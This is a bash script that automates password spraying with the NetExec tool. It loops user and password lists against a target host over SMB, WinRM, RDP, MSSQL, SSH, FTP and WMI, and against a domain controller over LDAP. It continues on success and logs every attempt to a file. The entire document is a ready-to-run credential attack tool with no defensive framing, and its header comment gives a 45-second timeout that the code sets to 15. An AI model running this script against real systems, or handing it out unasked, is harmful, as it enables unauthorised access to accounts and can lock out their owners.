#!/bin/bash

# nxc_multi_spray.sh - Multi-protocol NetExec sprayer with 45s timeout per command

USERS=""
PASSWORDS=""
HOST=""
DC=""
OUTPUT=""
TIMEOUT_SEC=15   # Adjust if needed (e.g., 60 for slower networks)

while getopts u:p:t:d:o: flag
do
    case "${flag}" in
        u) USERS=${OPTARG};;
        p) PASSWORDS=${OPTARG};;
        t) HOST=${OPTARG};;
        d) DC=${OPTARG};;
        o) OUTPUT=${OPTARG};;
    esac
done

if [ -z "$USERS" ] || [ -z "$PASSWORDS" ] || [ -z "$HOST" ] || [ -z "$OUTPUT" ]; then
    echo "Usage: $0 -u <user_or_list> -p <pass_or_list> -t <host_ip> [-d <dc_ip>] -o <output_file>"
    echo "  -t is required (target for SMB/WinRM/etc.)"
    echo "  -d is optional but required for LDAP spraying"
    exit 1
fi

# Protocols using the main host (-t)
PROTOCOLS_HOST=("smb" "winrm" "rdp" "mssql" "ssh" "ftp" "wmi")

# Add LDAP if DC provided
if [ -n "$DC" ]; then
    PROTOCOLS_HOST+=("ldap")
fi

> "$OUTPUT"

run_spray() {
    local proto=$1
    local target=$2
    local pass=$3
    echo "=== Spraying $proto against $target with password: $pass ===" >> "$OUTPUT"
    
    # Timeout wrapper to prevent hanging
    timeout $TIMEOUT_SEC nxc "$proto" "$target" -u "$USERS" -p "$pass" --continue-on-success >> "$OUTPUT" 2>&1
    local status=$?
    if [ $status -eq 124 ]; then
        echo "[!] TIMEOUT after ${TIMEOUT_SEC}s - moving to next protocol/password" >> "$OUTPUT"
    fi
    
    echo "" >> "$OUTPUT"
}

if [ -f "$PASSWORDS" ]; then
    while IFS= read -r pass; do
        [ -n "$pass" ] || continue
        for PROTO in "${PROTOCOLS_HOST[@]}"; do
            if [ "$PROTO" = "ldap" ]; then
                run_spray "$PROTO" "$DC" "$pass"
            else
                run_spray "$PROTO" "$HOST" "$pass"
            fi
        done
    done < "$PASSWORDS"
else
    for PROTO in "${PROTOCOLS_HOST[@]}"; do
        if [ "$PROTO" = "ldap" ]; then
            run_spray "$PROTO" "$DC" "$PASSWORDS"
        else
            run_spray "$PROTO" "$HOST" "$PASSWORDS"
        fi
    done
fi

if [ -z "$DC" ]; then
    echo "Warning: No DC IP provided (-d), LDAP spraying skipped." >> "$OUTPUT"
fi

echo "Spraying completed. Results saved to $OUTPUT"
